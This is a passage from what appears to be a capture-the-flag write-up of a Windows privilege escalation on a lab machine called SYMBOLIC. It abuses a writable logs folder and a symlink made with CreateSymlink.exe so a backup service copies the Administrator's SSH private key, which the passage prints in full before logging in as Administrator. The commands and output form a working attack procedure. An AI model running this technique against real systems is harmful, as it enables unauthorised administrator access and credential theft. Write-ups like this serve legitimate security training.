### Exploiting the Service through Symbolic Links

A symbolic link is a file object that points to another file object. The object being pointed to is called the target. The `p4yl0ad` user has full permissions on the logs folder in **htdocs** which can be leveraged to create a symbolic link to some other file we want to read. Let's try to get objects that represent the security descriptor of **logs** folder.

Let's use the cmdlet `Get-Acl` which gets objects that represent the security descriptor of a file or resource.

```
PS C:\backup>poweshell Get-Acl C:\xampp\htdocs\logs | fl

Path   : Microsoft.PowerShell.Core\FileSystem::C:\xampp\htdocs\logs 
Owner  : BUILTIN\Administrators
Group  : SYMBOLIC\None
Access : SYMBOLIC\p4yl0ad Allow  FullControl
         SYMBOLIC\p4yl0ad Allow  FullControl
         NT AUTHORITY\SYSTEM Allow  FullControl
         BUILTIN\Administrators Allow  FullControl
         BUILTIN\Users Allow  ReadAndExecute, Synchronize
         BUILTIN\Users Allow  AppendData
         BUILTIN\Users Allow  CreateFiles
         CREATOR OWNER Allow  268435456
```

Before creating a symlink, we need to remove the **request.log** file and anything else in the same folder.

```
PS C:\windows\tasks> del "C:\xampp\htdocs\logs"

Confirm
The item at C:\xampp\htdocs\logs has children and the Recurse parameter was not specified. If you continue, all children will be removed with the item. Are you sure you want to continue?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "Y"): Y
```

Next, we need to create a symlink. To do this without administrator rights, we need to create a `Mount Point` such that **C:\xampp\htdocs\** points to **\RPC Control\** object directory. We then create a Symlink such that **\RPC Control\logs** points to **\?\C:\Users\Administrator.ssh\id_rsa**.

We can do this by using [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools/releases/download/v1.0/Release.7z), a tool for testing various symbolic link types of Windows. We need to save the 7zip file to our Kali machine and the unzip it.

```
┌──(kali㉿kali)-[~]
└─$ sudo 7za e Release.7z
7-Zip (a) [64] 16.02 : Copyright (c) 1999-2016 Igor Pavlov : 2016-05-21
p7zip Version 16.02 (locale=en_US.UTF-8,Utf16=on,HugeFiles=on,64 bits,4 CPUs Intel(R) Core(TM) i5-1038NG7 CPU @ 2.00GHz (706E5),ASM,AES-NI)

Scanning the drive for archives:
1 file, 197274 bytes (193 KiB)

Extracting archive: Release.7z
--
Path = Release.7z
Type = 7z
Physical Size = 197274
Headers Size = 455
Method = LZMA2:1536k BCJ
Solid = +
Blocks = 2

Everything is Ok

Files: 14
Size:       1442410
Compressed: 197274
```

We need to move the **CreateSymlink.exe** file to the target machine.

```
┌──(kali㉿kali)-[~]
└─$ scp -i deployment_key.txt /home/kali/Downloads/CreateSymlink.exe p4yl0ad@192.168.120.235:C:\Windows\Tasks/CreateSymlink.exe
```
#### Put in C:\Windows\Tasks

Then create the symbolic link.

```
PS C:\windows\tasks> ./CreateSymlink.exe "C:\xampp\htdocs\logs\request.log" "C:\Users\Administrator\.ssh\id_rsa"
Opened Link \RPC Control\request.log -> \??\C:\Users\Administrator\.ssh\id_rsa: 00000154
Press ENTER to exit and delete the symlink
```

After a few minutes, we can visit and read the logs from **C:\backup\logs**.

```
p4yl0ad@SYMBOLIC C:\backup\logs>type 10-11-2021_10_59_20 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn 
NhAAAAAwEAAQAAAQEAqH5suZzgOsiF1KShlQM6BqYc4eheP78shoUYqpL/oe43c4eACPAw 
n8ccS0emiVei942Ff/EptW7Jw/ta0cL06xJYH0x2QiMvZjPYUUjFxpZQMhdDRj+w1Ak1TS 
cIkAaBwHtzok5pLrN4dqTGJKuwkM95Tr6j3bfCqhXIyjI2T5+kjKBH8m7vr9QtkyTfwKIl 
Z1hxRWRFmvqLFIJrtY+FKmkir74duT7qvd2Aw7C8u1xVvvWHW6nHLqRQRcpUB/yaBz9iwQ 
pcZnUGUDK2qv1Zwj/6Z6da4y/PBzvFrEhOa5EFpuuB0Q1TdErrF7wllfzpVCINm1bg9Nep 
fukupefb1QAAA9DBeaYKwXmmCgAAAAdzc2gtcnNhAAABAQCofmy5nOA6yIXUpKGVAzoGph 
zh6F4/vyyGhRiqkv+h7jdzh4AI8DCfxxxLR6aJV6L3jYV/8Sm1bsnD+1rRwvTrElgfTHZC 
Iy9mM9hRSMXGllAyF0NGP7DUCTVNJwiQBoHAe3OiTmkus3h2pMYkq7CQz3lOvqPdt8KqFc 
jKMjZPn6SMoEfybu+v1C2TJN/AoiVnWHFFZEWa+osUgmu1j4UqaSKvvh25Puq93YDDsLy7 
XFW+9YdbqccupFBFylQH/JoHP2LBClxmdQZQMraq/VnCP/pnp1rjL88HO8WsSE5rkQWm64 
HRDVN0SusXvCWV/OlUIg2bVuD016l+6S6l59vVAAAAAwEAAQAAAQBdN+SrJDGiFAKGzLZg 
nLJjr09XZJmQJxJZMhWdeUpYqlSfZB3f1BLystPiijeG0Kdm0jNDv4bVy/9woAV0+6lIzJ 
NYbZMXsCOvJYvOHLbe0ZZ4wAoGOYJ5LMcCck/4bsEmXqZw63Sh08UXzr2Y2CwNUdvJRwud 
xOa79uVpiDIoBkLCq+A/COTKIinsAFRoZV8KbSwen2h/ccBIrdPQrIydaxbZ8RciT3Y+2t 
ZP2LAXiENw4jcP5RaUz6FaBYv+GUjRLcjzTd0uM4BAco9tdl+itSBc5GkwDJx9mUp1b2o+ 
E+earEvIb7rr7kLc7tFGD1eHis2tIo1KzDYG0WN6Oq7ZAAAAgFxGPzkZmO1Dl413IekdqR 
lGHYTBSu5e2nFj7G2V0oS6Q6UNktpgNToLaHrktBCHx0FNe3c0bgLJOW1OV9H8mUiBQgyr 
LOiXx0hWALQFRDiYEc/uPbst+9226Wbsqv+YjgPtRGpNIitPZs2Tl7RWGinn47b3G6mKQI 
yOGsCj4hINAAAAgQDUirv9D9m38JQGBXVUn/RHonXfCHFTW7AcdmId6L6QDK8sXwl0U5WM 
UhY9mhMRLaodRmPq0AyFIxOaLbeZxgzh3yDsHDc1mAHWynvBx24rNL7MT2W9DGfZNc56ht 
+wKkCVjQdZxry/s05wzU7RYX211Kzj0xD2F433yx7MTFV9KwAAAIEAyvILIgppBSwlKzlI
WBpwcZ4bcmWJQbNANdy87kgsxwLezVCNAJWj/7kjygcRnkc3NJubAJsssiqzXPbwW13msI
cxC7nUxadCYVPY/ThbgVnNWvw/tawJxkVniCEzlPeSvQOmvalVw5zFhvaFr6zC4tizPqdT
wMY0GOfUpehViv8AAAAWYWRtaW5pc3RyYXRvckBTWU1CT0xJQwECAwQF
-----END OPENSSH PRIVATE KEY-----
```

Now, we can use the administrator's SSH key to connect to the server via SSH.

```
┌──(kali㉿kali)-[~]
└─$ ssh -i id_rsa Administrator@192.168.36.131                                                                                                                                                             
Microsoft Windows [Version 10.0.17763.737]                                                                                                                                                                         
(c) 2018 Microsoft Corporation. All rights reserved. 

administrator@SYMBOLIC C:\Users\Administrator>whoami 
symbolic\administrator

administrator@SYMBOLIC C:\Users\Administrator>hostname
SYMBOLIC

administrator@SYMBOLIC C:\Users\Administrator>
```

We now have Administrator access on the target system!